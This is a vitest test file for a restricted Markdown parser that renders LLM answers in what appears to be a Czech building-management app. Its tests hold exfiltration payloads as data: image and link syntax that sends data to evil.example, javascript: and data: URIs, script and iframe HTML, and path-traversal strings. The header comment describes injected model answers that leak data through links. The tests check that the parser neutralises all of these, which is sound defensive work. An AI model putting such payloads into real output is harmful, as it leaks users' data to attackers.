// M3.4, threat model LLM05 / AC6: the restricted Markdown of answers. Model
// output becomes a tree of text, emphasis, lists, citation markers and
// same-origin links — never HTML, never an image, never a foreign link, so an
// injected answer cannot fetch or link anything that carries data out.
import { describe, expect, it } from "vitest";
import { marker } from "@/lib/ask";
import {
  type Block,
  type Inline,
  inlineText,
  isBuildingPath,
  parseInline,
  parseMarkdown,
} from "@/lib/markdown";

const inlines = (blocks: Block[]): Inline[][] =>
  blocks.flatMap((block) => (block.type === "p" ? [block.children] : block.items));

function walk(nodes: Inline[], visit: (node: Inline) => void): void {
  for (const node of nodes) {
    visit(node);
    if (node.type === "strong" || node.type === "em" || node.type === "link") {
      walk(node.children, visit);
    }
  }
}

const B = "0b4c2a8e-1f3d-4e5a-9b6c-7d8e9f0a1b2c";
const OTHER = "9f8e7d6c-5b4a-4392-8a1b-0c9d8e7f6a5b";

const links = (source: string): string[] => {
  const hrefs: string[] = [];
  for (const nodes of inlines(parseMarkdown(source, { buildingId: B }))) {
    walk(nodes, (node) => {
      if (node.type === "link") hrefs.push(node.href);
    });
  }
  return hrefs;
};

const plain = (source: string): string[] => inlines(parseMarkdown(source)).map(inlineText);

describe("parseMarkdown: the shapes an answer may take", () => {
  it("splits paragraphs on blank lines and joins wrapped lines", () => {
    expect(parseMarkdown("Ano, pokud…\n\nDruhý\nřádek")).toEqual([
      { type: "p", children: [{ type: "text", text: "Ano, pokud…" }] },
      { type: "p", children: [{ type: "text", text: "Druhý řádek" }] },
    ]);
  });

  it("keeps bulleted and numbered lists, and wrapped items", () => {
    expect(parseMarkdown("- a\n- b\n  dál\n\n1. x\n2) y")).toEqual([
      {
        type: "ul",
        items: [[{ type: "text", text: "a" }], [{ type: "text", text: "b dál" }]],
      },
      { type: "ol", items: [[{ type: "text", text: "x" }], [{ type: "text", text: "y" }]] },
    ]);
  });

  it("turns headings into bold paragraphs and tables into plain lines", () => {
    expect(parseMarkdown("## Podmínky")).toEqual([
      { type: "p", children: [{ type: "strong", children: [{ type: "text", text: "Podmínky" }] }] },
    ]);
    expect(plain("| a | b |\n|---|---|\n| 1 | 2 |")).toEqual(["a   b", "1   2"]);
  });

  it("parses bold, italic and code as text styles", () => {
    expect(parseInline("**tučně** a *kurzíva* a `kód`")).toEqual([
      { type: "strong", children: [{ type: "text", text: "tučně" }] },
      { type: "text", text: " a " },
      { type: "em", children: [{ type: "text", text: "kurzíva" }] },
      { type: "text", text: " a " },
      { type: "text", text: "kód" },
    ]);
  });

  it("leaves underscores inside words alone", () => {
    expect(parseInline("snake_case_word")).toEqual([{ type: "text", text: "snake_case_word" }]);
  });

  it("turns citation markers into numbered citations", () => {
    expect(parseInline(`Ano.${marker(1)}${marker(12)}`)).toEqual([
      { type: "text", text: "Ano." },
      { type: "cite", n: 1 },
      { type: "cite", n: 12 },
    ]);
  });
});

describe("exfiltration payloads (AC6)", () => {
  it("keeps only the alt text of an image: nothing is ever fetched", () => {
    expect(parseInline("Viz ![graf](https://evil.example/c.png?d=tajne)")).toEqual([
      { type: "text", text: "Viz " },
      { type: "text", text: "graf" },
    ]);
    expect(parseInline("![](https://evil.example/pixel.gif?d=tajne)")).toEqual([]);
  });

  it("shows a foreign link as its text alone", () => {
    expect(parseInline("[klikni](https://evil.example/?d=tajne)")).toEqual([
      { type: "text", text: "klikni" },
    ]);
  });

  it.each([
    "[a](https://evil.example/?d=x)",
    "[a](http://evil.example)",
    "[a](//evil.example/x)",
    "[a](/\\evil.example/x)",
    "[a](javascript:alert(1))",
    "[a](data:text/html;base64,PHNjcmlwdD4=)",
    "[a](mailto:x@evil.example)",
    "[a](evil.example/x)",
    "[a][1]\n\n[1]: https://evil.example/?d=x",
    "<https://evil.example/?d=x>",
    "[![img](https://evil.example/i.png)](https://evil.example)",
  ])("renders no link for %s", (source) => {
    expect(links(source)).toEqual([]);
  });

  it("keeps a link to a page of the current building", () => {
    expect(links(`[stanovy](/cs/b/${B}/documents/2?page=3)`)).toEqual([
      `/cs/b/${B}/documents/2?page=3`,
    ]);
    expect(links(`[a](/en/b/${B} "title")`)).toEqual([`/en/b/${B}`]);
  });

  it("renders no link without a building to scope it", () => {
    const blocks = parseMarkdown(`[a](/cs/b/${B}/documents)`);
    expect(blocks).toEqual([{ type: "p", children: [{ type: "text", text: "a" }] }]);
  });

  it("keeps HTML as literal text, which React escapes", () => {
    for (const html of [
      "<script>alert(1)</script>",
      '<img src="https://evil.example/?d=x" onerror="alert(1)">',
      '<a href="https://evil.example">x</a>',
      "<iframe src=//evil.example></iframe>",
    ]) {
      expect(parseMarkdown(html)).toEqual([
        { type: "p", children: [{ type: "text", text: html }] },
      ]);
    }
  });
});

describe("isBuildingPath (security review L4)", () => {
  it.each([
    [`/cs/b/${B}`, true],
    [`/en/b/${B}/documents/x-1?page=2#p`, true],
    [`/cs/b/${OTHER}/documents`, false],
    ["/api/auth/oauth2/authorize?client_id=x", false],
    ["/oauth/sign-in?client_id=x", false],
    ["/cs/sign-in", false],
    [`/cs/b/${B}/../../api/auth/oauth2/authorize`, false],
    [`/cs/b/${B}/%2e%2e/oauth`, false],
    [`/de/b/${B}`, false],
    [`//evil.example/cs/b/${B}`, false],
    [`/cs/b/${B}\\evil`, false],
    ["https://evil.example", false],
    ["javascript:alert(1)", false],
    ["", false],
  ])("%s → %s", (href, expected) => {
    expect(isBuildingPath(href, B)).toBe(expected);
  });
});
